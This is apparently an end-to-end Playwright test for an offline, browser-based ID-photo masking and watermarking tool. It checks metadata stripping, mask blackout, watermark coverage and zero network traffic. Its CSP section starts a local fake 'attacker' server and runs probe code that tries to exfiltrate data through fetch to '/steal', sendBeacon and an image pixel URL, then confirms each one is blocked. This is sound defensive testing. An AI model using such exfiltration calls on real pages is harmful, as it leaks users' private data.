#!/usr/bin/env python3
"""端到端測試（Playwright + Pillow）。

    python tests/e2e.py

會做的事：
1. 用 tools/serve.py 起本機伺服器（套用 public/_headers）
2. 手機尺寸 390x844 開頁面，載入後立刻切成離線
3. 上傳假身分證 → 填用途 → 用滑鼠和觸控各畫一個遮罩 → 下載
4. 檢查輸出：EXIF/GPS 已去除、遮罩區是黑的、浮水印鋪滿四個象限
5. 檢查網路紀錄：只有頁面本身，處理過程零請求
6. 檢查 CSP 真的擋得住 fetch / 圖片外連
7. 用 file:// 開啟單一 HTML 檔，離線再跑一次
截圖與成品存到 docs/
"""
import pathlib
import socket
import subprocess
import sys
import tempfile
import time
import warnings

warnings.filterwarnings("ignore", category=DeprecationWarning)

from PIL import Image
from playwright.sync_api import sync_playwright

ROOT = pathlib.Path(__file__).resolve().parent.parent
DOCS = ROOT / "docs"
DOCS.mkdir(exist_ok=True)
IMG_W, IMG_H = 1600, 1010
# 假證件上要遮的兩列（圖片座標）
MASK_BIRTH = (320, 335, 900, 420)
MASK_ID = (320, 740, 900, 830)

results = []


def check(name, ok, detail=""):
    results.append((name, ok))
    print(("PASS " if ok else "FAIL ") + name + (f"  ({detail})" if detail else ""))


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


VIOLATION_HOOK = """
window.__csp = [];
document.addEventListener('securitypolicyviolation', e => {
  window.__csp.push(e.violatedDirective + ' ' + e.blockedURI);
});
"""


def canvas_point(page, ix, iy):
    box = page.locator("#canvas").bounding_box()
    return box["x"] + ix / IMG_W * box["width"], box["y"] + iy / IMG_H * box["height"]


def mouse_drag(page, rect):
    x0, y0 = canvas_point(page, rect[0], rect[1])
    x1, y1 = canvas_point(page, rect[2], rect[3])
    page.mouse.move(x0, y0)
    page.mouse.down()
    page.mouse.move((x0 + x1) / 2, (y0 + y1) / 2, steps=5)
    page.mouse.move(x1, y1, steps=5)
    page.mouse.up()


def touch_drag(page, cdp, rect):
    x0, y0 = canvas_point(page, rect[0], rect[1])
    x1, y1 = canvas_point(page, rect[2], rect[3])
    cdp.send("Input.dispatchTouchEvent", {"type": "touchStart", "touchPoints": [{"x": x0, "y": y0}]})
    for i in range(1, 9):
        t = i / 8
        cdp.send("Input.dispatchTouchEvent", {"type": "touchMove",
                 "touchPoints": [{"x": x0 + (x1 - x0) * t, "y": y0 + (y1 - y0) * t}]})
    cdp.send("Input.dispatchTouchEvent", {"type": "touchEnd", "touchPoints": []})


def run_flow(page, fake, out_path, cdp=None, shots=False):
    page.set_input_files("#file", str(fake))
    page.wait_for_selector("#stage:not(.hidden)")
    if shots:
        page.screenshot(path=str(DOCS / "mobile-1-photo.png"))
    page.click("#to2")
    # 沒填用途不能往下
    page.click("#to3")
    check("沒填用途會被擋下", page.is_visible("#purposeErr"))
    page.fill("#purpose", "租屋")
    if shots:
        page.screenshot(path=str(DOCS / "mobile-2-watermark.png"))
    page.click("#to3")
    page.wait_for_selector("#step3:not(.hidden)")
    page.wait_for_timeout(100)
    page.locator("#canvas").scroll_into_view_if_needed()
    mouse_drag(page, MASK_BIRTH)
    if cdp:
        touch_drag(page, cdp, MASK_ID)
    else:
        mouse_drag(page, MASK_ID)
    n = page.inner_text("#maskCount")
    check("滑鼠＋觸控各畫一個遮罩", n == "2", f"maskCount={n}")
    if shots:
        page.screenshot(path=str(DOCS / "mobile-3-mask.png"))
    page.click("#to4")
    page.wait_for_selector("#step4:not(.hidden)")
    page.wait_for_timeout(100)
    if shots:
        page.screenshot(path=str(DOCS / "mobile-4-download.png"))
    with page.expect_download() as dl:
        page.click("#downloadBtn")
    d = dl.value
    d.save_as(str(out_path))
    check("下載檔名", d.suggested_filename.startswith("證件_租屋_") and d.suggested_filename.endswith(".jpg"),
          d.suggested_filename)


def verify_output(path, src):
    im = Image.open(path)
    check("輸出尺寸與原圖一致", im.size == (IMG_W, IMG_H), str(im.size))
    exif = im.getexif()
    check("輸出沒有 EXIF / GPS", len(exif) == 0 and "exif" not in im.info, f"tags={len(exif)}")
    src_exif = Image.open(src).getexif()
    check("（對照）原始檔確實有 GPS", 0x8825 in src_exif)
    rgb = im.convert("RGB")
    orig = Image.open(src).convert("RGB")
    for name, r in (("出生欄", MASK_BIRTH), ("統一編號欄", MASK_ID)):
        crop = rgb.crop(r)
        px = list(crop.getdata())
        # 遮罩上面還會疊浮水印，所以看「幾乎沒有亮像素」
        bright = sum(1 for p in px if max(p) > 140) / len(px)
        check(f"{name}已塗黑", bright < 0.01, f"亮像素比例={bright:.4f}")
    # 浮水印要鋪滿：四個象限都要出現偏紅、且跟原圖不同的像素
    w, h = IMG_W, IMG_H
    ok_all = True
    for qx in (0, 1):
        for qy in (0, 1):
            box = (qx * w // 2, qy * h // 2, (qx + 1) * w // 2, (qy + 1) * h // 2)
            a, b = rgb.crop(box).getdata(), orig.crop(box).getdata()
            reddish = sum(1 for p, o in zip(a, b) if p[0] - p[2] > 40 and abs(p[0] - o[0]) + abs(p[2] - o[2]) > 40)
            ratio = reddish / (len(a))
            ok_all &= ratio > 0.02
    check("浮水印鋪滿四個象限", ok_all)


def attacker_server():
    """假的「收資料」伺服器：任何請求打到它就記下來。用來證明瀏覽器真的沒送出。"""
    import http.server
    import threading
    hits = []

    class H(http.server.BaseHTTPRequestHandler):
        def _hit(self):
            hits.append(self.command + " " + self.path)
            self.send_response(204)
            self.end_headers()
        do_GET = do_POST = _hit

        def log_message(self, *a):
            pass

    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, hits


def main():
    tmp = pathlib.Path(tempfile.mkdtemp())
    fake = tmp / "fake_id.jpg"
    subprocess.run([sys.executable, str(ROOT / "tests" / "make_fake_id.py"), str(fake)], check=True)
    Image.open(fake).save(DOCS / "test-input-fake-id.jpg", quality=85)

    r = subprocess.run([sys.executable, str(ROOT / "tools" / "update_csp.py"), "--check"])
    check("CSP hash 與內嵌程式一致", r.returncode == 0)

    port = free_port()
    server = subprocess.Popen([sys.executable, str(ROOT / "tools" / "serve.py"), str(port)],
                              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    base = f"http://127.0.0.1:{port}/"
    for _ in range(50):
        try:
            socket.create_connection(("127.0.0.1", port), timeout=0.2).close()
            break
        except OSError:
            time.sleep(0.1)
    try:
        with sync_playwright() as pw:
            try:
                browser = pw.chromium.launch()
            except Exception:  # 沒裝 Playwright 自帶的 Chromium 就改用本機 Chrome
                browser = pw.chromium.launch(channel="chrome", headless=True)
            ctx = browser.new_context(viewport={"width": 390, "height": 844}, device_scale_factor=3,
                                      is_mobile=True, has_touch=True, accept_downloads=True,
                                      locale="zh-TW")
            ctx.add_init_script(VIOLATION_HOOK)
            page = ctx.new_page()
            reqs, console_err = [], []
            page.on("request", lambda q: reqs.append(q.url))
            page.on("console", lambda m: m.type == "error" and console_err.append(m.text))
            page.on("pageerror", lambda e: console_err.append(str(e)))

            resp = page.goto(base)
            csp = resp.headers.get("content-security-policy", "")
            check("伺服器回應帶 CSP 標頭", "connect-src 'none'" in csp and "frame-ancestors 'none'" in csp)
            page.wait_for_load_state("load")
            page.screenshot(path=str(DOCS / "mobile-390x844.png"))
            page.screenshot(path=str(DOCS / "mobile-full-page.png"), full_page=True)
            loaded = list(reqs)

            # ---- 離線跑完整流程 ----
            ctx.set_offline(True)
            page.wait_for_timeout(200)
            check("離線時頁面顯示離線狀態", "離線" in page.inner_text("#netText"))
            cdp = ctx.new_cdp_session(page)
            out = DOCS / "result-sample.jpg"
            run_flow(page, fake, out, cdp=cdp, shots=True)
            verify_output(out, fake)
            during = [u for u in reqs[len(loaded):] if not u.startswith(("blob:", "data:"))]
            check("處理照片過程中零網路請求", during == [], str(during))
            check("頁面載入只抓自己（同源）", all(u.startswith(base) for u in loaded), str(loaded))
            print("   載入時的請求：", loaded)

            # ---- 清除 ----
            page.click("#clearBtn")
            w = page.evaluate("document.getElementById('canvas').width")
            check("清除後畫布歸零、回到第 1 步", w == 0 and page.is_visible("#step1"))
            ctx.set_offline(False)

            # ---- CSP 是否真的擋得住（在線上狀態測，證明是 CSP 不是斷網） ----
            check("正常使用過程沒有 console 錯誤", not console_err, str(console_err))
            v0 = page.evaluate("window.__csp")
            check("正常使用過程沒有任何 CSP 違規", v0 == [], str(v0))
            page.evaluate("window.__csp = []")
            evil, hits = attacker_server()
            evil_url = f"http://localhost:{evil.server_address[1]}"
            probes = page.evaluate("""async (evil) => {
              const out = {};
              try { await fetch(evil + '/steal', {method:'POST', body:'x'}); out.fetchExt = 'sent'; }
              catch (e) { out.fetchExt = 'blocked'; }
              try { await fetch('/'); out.fetchSelf = 'sent'; } catch (e) { out.fetchSelf = 'blocked'; }
              try { navigator.sendBeacon(evil + '/beacon', 'x'); } catch (e) {}
              await new Promise(r => { const i = new Image(); i.onload = i.onerror = r; i.src = evil + '/pixel.png?leak=1'; });
              await new Promise(r => setTimeout(r, 800));
              return out;
            }""", evil_url)
            viol = sorted(set(page.evaluate("window.__csp")))
            check("CSP 擋下 fetch（外部與同源）", probes["fetchExt"] == "blocked" and probes["fetchSelf"] == "blocked",
                  str(probes))
            check("外部伺服器收到 0 個請求（fetch / beacon / 圖片都被擋）", hits == [],
                  f"hits={hits} violations={viol}")
            evil.shutdown()
            href = page.get_attribute("#selfDl", "href")
            check("「下載這個工具」連結指向自己", href == "/", str(href))
            ctx.close()

            # ---- file:// 單檔離線 ----
            ctx2 = browser.new_context(viewport={"width": 390, "height": 844}, is_mobile=True, has_touch=True,
                                       accept_downloads=True, offline=True)
            ctx2.add_init_script(VIOLATION_HOOK)
            p2 = ctx2.new_page()
            errs2 = []
            p2.on("pageerror", lambda e: errs2.append(str(e)))
            p2.goto((ROOT / "public" / "index.html").as_uri())
            run_flow(p2, fake, tmp / "file_result.jpg", cdp=ctx2.new_cdp_session(p2))
            check("file:// 離線開單一 HTML 可用、無 CSP 違規",
                  not errs2 and p2.evaluate("window.__csp.length") == 0,
                  f"errs={errs2} csp={p2.evaluate('window.__csp')}")
            ctx2.close()
            browser.close()
    finally:
        server.terminate()

    failed = [n for n, ok in results if not ok]
    print(f"\n{len(results) - len(failed)}/{len(results)} 通過")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
